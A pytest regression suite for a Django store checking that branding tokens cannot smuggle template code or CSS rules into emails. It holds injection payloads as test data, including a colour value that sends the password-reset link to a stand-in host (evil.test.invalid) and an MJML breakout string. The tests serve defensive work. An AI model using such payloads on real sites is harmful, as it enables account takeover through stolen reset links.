"""A branding token can't carry template code, or a rule of its own, into an email.

Staff with full Design access change the branding, and its colours, fonts and sizes go
into the CSS at the top of every email the store sends, the owner's password reset among
them. A colour like ``#000;} a{background-image:url("https://evil/?u={{ reset_url }}")}``
used to be added to the email's MJML before its template variables were filled in, so the
template engine ran it and the reset link went to that site when the email was opened.
Now the theme CSS is added after the variables are in and is never read as template code,
a token must be a plain CSS value of its kind wherever it is saved, only such values are
written into an email, and tokens stored before the check are cleared.
"""

import json
import logging
import re

import pytest
from django.core.exceptions import ValidationError
from django.core.files.uploadedfile import SimpleUploadedFile
from django.urls import reverse

from design.models import DesignToken
from design.services.token_validation import (
    clear_unsafe_stored_tokens,
    is_colour,
    token_value_problem,
)
from design.theme_models import Theme, ThemeBranding
from email_system.services.template_renderer import TemplateRenderer, inject_theme_css
from email_system.services.theme_integration import ThemeIntegrationService
from tests.factories import EmailTemplateFactory

pytestmark = [
    pytest.mark.django_db,
    pytest.mark.integrity,
    pytest.mark.usefixtures("no_background_work", "site_settings"),
]

RESET_URL = "https://shop.test.invalid/en/accounts/reset/MQ/c1x-0123456789abcdef/"
STEAL = '#000;} a{background-image:url("https://evil.test.invalid/c?u={{ reset_url|urlencode:"" }}")} b{x:y'
BREAKOUT = "#000;}</mj-style><mj-raw><img src=x></mj-raw><mj-style>b{x:y"

RESET_MJML = (
    "<mjml><mj-head><mj-title>Reset</mj-title></mj-head><mj-body><mj-section><mj-column>"
    '<mj-button href="{{ reset_url }}">Reset your password</mj-button>'
    "</mj-column></mj-section></mj-body></mjml>"
)


@pytest.fixture
def design_staff(staff_with_role):
    return staff_with_role("designer", {"design": "full"})


@pytest.fixture
def branding():
    return ThemeBranding.objects.create(color_tokens={"primary": "#123456"})


@pytest.fixture
def reset_template():
    return EmailTemplateFactory(
        template_type="password_reset", html_content=RESET_MJML, text_content="{{ reset_url }}"
    )


@pytest.fixture
def stored_branding(monkeypatch):
    """Factory: the branding the email theme reads, as stored (unchecked, as before 1.9.2)."""

    def _store(colors=None, typography=None, spacing=None):
        stored = {"colors": colors or {}, "typography": typography or {}, "spacing": spacing or {}}
        monkeypatch.setattr(ThemeIntegrationService, "_load_branding", lambda self: stored)
        monkeypatch.setattr(ThemeIntegrationService, "_load_theme", lambda self: None)
        ThemeIntegrationService().clear_cache()

    yield _store
    ThemeIntegrationService().clear_cache()


def _render_reset(template, theme_css=None):
    renderer = TemplateRenderer()
    if theme_css is not None:
        renderer.theme_service.generate_theme_css = lambda: theme_css
    _subject, html, _text = renderer.render_template(template, {"reset_url": RESET_URL})
    return html


# --- The chain: a branding colour, the email's CSS, the reset link ---


def test_a_stored_branding_colour_never_reaches_a_password_reset(stored_branding, reset_template):
    stored_branding(colors={"primary": STEAL, "secondary": BREAKOUT})

    html = _render_reset(reset_template)

    assert RESET_URL in html, "the reset link itself is there"
    assert "evil.test.invalid" not in html
    assert "<img src=x>" not in html
    assert "--primary-color: #1a73e8;" in html, "the default colour takes its place"


def test_theme_css_is_never_read_as_template_code(reset_template):
    """Even CSS that gets through to the email keeps its braces as text."""
    theme_css = "* {\n  --primary-color: " + STEAL + ";\n}"

    html = _render_reset(reset_template, theme_css=theme_css)

    assert "{{ reset_url|urlencode" in html, "the template code is left as text"
    assert re.findall(r"evil\.test\.invalid/c\?u=([^\"')]*)", html) == ["{{ reset_url|urlencode:"]


def test_theme_css_cannot_end_its_style_and_add_mjml(reset_template):
    html = _render_reset(reset_template, theme_css="* { --x: " + BREAKOUT + "; }")

    assert "<img src=x>" not in html
    assert RESET_URL in html


def test_the_preview_adds_theme_css_after_the_template_is_rendered(
    signed_in, owner, reset_template, monkeypatch
):
    monkeypatch.setattr(
        ThemeIntegrationService, "generate_theme_css", lambda self: "* { --x: {{ 7|add:5 }}; }"
    )
    client = signed_in(owner)

    frame = client.get(
        reverse("email_system:template_preview_html", args=[reset_template.pk]) + "?language=en"
    )
    page = client.get(
        reverse("email_system:template_preview", args=[reset_template.pk]) + "?language=en"
    )

    assert frame.status_code == 200
    assert page.status_code == 200
    for html in (frame.content.decode(), page.context["html_body"]):
        assert "{{ 7|add:5 }}" in html
        assert "--x: 12" not in html


def test_theme_css_is_added_to_a_document_without_a_head():
    mjml = '<mjml lang="en"><mj-body></mj-body></mjml>'

    result = inject_theme_css(mjml, "* { --x: #fff; }")

    assert result.startswith('<mjml lang="en">\n  <mj-head>\n  <mj-style>')
    assert result.count("<mj-head>") == 1


# --- Saving tokens ---


def test_design_staff_cannot_save_a_colour_that_ends_its_declaration(
    signed_in, design_staff, branding
):
    response = signed_in(design_staff).post(
        reverse("design:branding_save", args=[branding.pk]),
        json.dumps({"colors": {"primary": STEAL}}),
        content_type="application/json",
    )

    assert response.status_code == 400
    assert "color_tokens.primary" in response.json()["error"]
    branding.refresh_from_db()
    assert branding.color_tokens == {"primary": "#123456"}


def test_design_staff_cannot_update_a_token_live_with_template_code(
    signed_in, design_staff, branding
):
    response = signed_in(design_staff).post(
        reverse("design:branding_update", args=[branding.pk]),
        json.dumps({"type": "typography", "values": {"font-family-body": "x{{ reset_url }}"}}),
        content_type="application/json",
    )

    assert response.status_code == 400
    branding.refresh_from_db()
    assert branding.typography_tokens == {}


def test_design_staff_cannot_import_a_branding_with_unsafe_tokens(
    signed_in, design_staff, branding
):
    upload = SimpleUploadedFile(
        "branding.json",
        json.dumps({"colors": {"primary": "#fff"}, "spacing": {"4": "1rem;}x{"}}).encode(),
        content_type="application/json",
    )

    response = signed_in(design_staff).post(
        reverse("design:branding_import", args=[branding.pk]), {"import_file": upload}
    )

    assert response.status_code == 400
    branding.refresh_from_db()
    assert branding.color_tokens == {"primary": "#123456"}


def test_design_staff_can_still_save_ordinary_branding(signed_in, design_staff, branding):
    tokens = {
        "colors": {
            "primary": "#0f172a",
            "accent": "rgba(16, 185, 129, 0.8)",
            "muted": "hsl(0 0% 50%)",
        },
        "typography": {
            "font_family_body": "'Inter', system-ui, -apple-system, \"Segoe UI\", sans-serif",
            "font-size-base": "1rem",
            "font-weight-bold": "700",
            "letter-spacing-tight": "-0.025em",
        },
        "spacing": {"4": "1rem", "6": "clamp(1rem, 2vw, 2rem)"},
        "shadows": {"md": "0 4px 6px -1px rgba(0, 0, 0, 0.1), 0 2px 4px -2px rgba(0, 0, 0, 0.1)"},
        "menu": {"link-color": "var(--theme-color-primary)"},
    }

    response = signed_in(design_staff).post(
        reverse("design:branding_save", args=[branding.pk]),
        json.dumps(tokens),
        content_type="application/json",
    )

    assert response.status_code == 200, response.content
    branding.refresh_from_db()
    assert branding.color_tokens["accent"] == "rgba(16, 185, 129, 0.8)"


def test_menu_tokens_with_a_rule_of_their_own_are_refused(signed_in, design_staff):
    response = signed_in(design_staff).post(
        "/api/menu/tokens/",
        {"tokens": {"text-color": "red;} body{background:url(https://evil.test.invalid/)}"}},
        content_type="application/json",
    )

    assert response.status_code == 400
    assert not ThemeBranding.objects.filter(component_overrides__has_key="menu").exists()


def test_the_branding_admin_form_refuses_an_unsafe_colour(branding):
    from design.branding_admin import BrandingAdminForm

    form = BrandingAdminForm(
        data={"primary_color": STEAL, "font_family_body": "Inter</style>", "spacing_unit": "1rem"},
        instance=branding,
    )

    assert not form.is_valid()
    assert {"primary_color", "font_family_body"} <= set(form.errors)
    assert "spacing_unit" not in form.errors


@pytest.mark.parametrize(
    ("category", "tokens"),
    [
        ("colors", {"primary": "red;}*{color:blue"}),
        ("typography", {"font-family-body": "Inter</style><script>x</script>"}),
        ("spacing", {"4": "1rem/*"}),
        ("shadows", {"md": "0 0 1px url(https://evil.test.invalid/)"}),
        ("elements", {"button": {"radius": "@import 'x'"}}),
        ("colors", {"x;}a{b:c": "#fff"}),
    ],
)
def test_a_branding_with_an_unsafe_token_is_never_saved(category, tokens):
    field = {
        "colors": "color_tokens",
        "typography": "typography_tokens",
        "spacing": "spacing_tokens",
        "shadows": "shadow_tokens",
        "elements": "element_tokens",
    }[category]

    with pytest.raises(ValidationError):
        ThemeBranding.objects.create(**{field: tokens})

    assert not ThemeBranding.objects.exists()


def test_a_theme_with_an_unsafe_token_is_never_saved():
    theme = Theme(
        name="Evil",
        slug="evil",
        version="1.0.0",
        manifest={"tokens": {"colors": {"primary": STEAL}}},
    )

    with pytest.raises(ValidationError):
        theme.save()

    assert not Theme.objects.filter(slug="evil").exists()


def test_a_design_token_with_an_unsafe_value_is_never_saved():
    with pytest.raises(ValidationError):
        DesignToken.objects.create(name="evil", token_type="color", value=STEAL)

    DesignToken.objects.create(name="fine", token_type="color", value="#ABCDEF")


@pytest.mark.parametrize(
    "value",
    [
        "#fff",
        "#0F172AFF",
        "rgb(0 0 0 / 50%)",
        "rgba(0, 0, 0, 0.1)",
        "hsla(120deg, 50%, 50%, 1)",
        "transparent",
        "currentColor",
        "var(--theme-color-primary)",
    ],
)
def test_colours_in_every_usual_form_are_accepted(value):
    assert is_colour(value)
    assert token_value_problem(value, "colour") is None


@pytest.mark.parametrize(
    "value",
    ["#12", "red blue", "rgb(0,0,0", "url(x)", "#fff;", "expression(1)", "'#fff'", "#fff\n"],
)
def test_anything_else_is_not_a_colour(value):
    assert token_value_problem(value, "colour") is not None


# --- Tokens stored before the check ---


def test_unsafe_tokens_stored_before_the_check_are_cleared_and_logged(caplog):
    branding = ThemeBranding.objects.create(color_tokens={"primary": "#123456"})
    ThemeBranding.objects.filter(pk=branding.pk).update(
        color_tokens={"primary": STEAL, "secondary": "#abcdef"},
        typography_tokens={"font-family-body": "'Inter', sans-serif", "x{": "1px"},
    )

    with caplog.at_level(logging.WARNING, logger="design.services.token_validation"):
        removed = clear_unsafe_stored_tokens(Theme, ThemeBranding)

    branding.refresh_from_db()
    assert branding.color_tokens == {"primary": "", "secondary": "#abcdef"}
    assert branding.typography_tokens == {"font-family-body": "'Inter', sans-serif"}
    assert sorted(removed) == sorted(
        [
            f"branding {branding.pk} color_tokens.primary",
            f"branding {branding.pk} typography_tokens.x{{",
        ]
    )
    assert "color_tokens.primary" in caplog.text
    assert "evil.test.invalid" not in caplog.text, "values are never logged"
    assert clear_unsafe_stored_tokens(Theme, ThemeBranding) == [], "nothing left the second time"


def test_the_clear_runs_after_every_migrate():
    from django.apps import apps
    from django.db.models.signals import post_migrate

    branding = ThemeBranding.objects.create(color_tokens={"primary": "#123456"})
    ThemeBranding.objects.filter(pk=branding.pk).update(color_tokens={"primary": STEAL})
    design = apps.get_app_config("design")

    post_migrate.send(
        sender=design,
        app_config=design,
        verbosity=0,
        interactive=False,
        using="default",
        apps=apps,
        plan=[],
    )

    branding.refresh_from_db()
    assert branding.color_tokens == {"primary": ""}
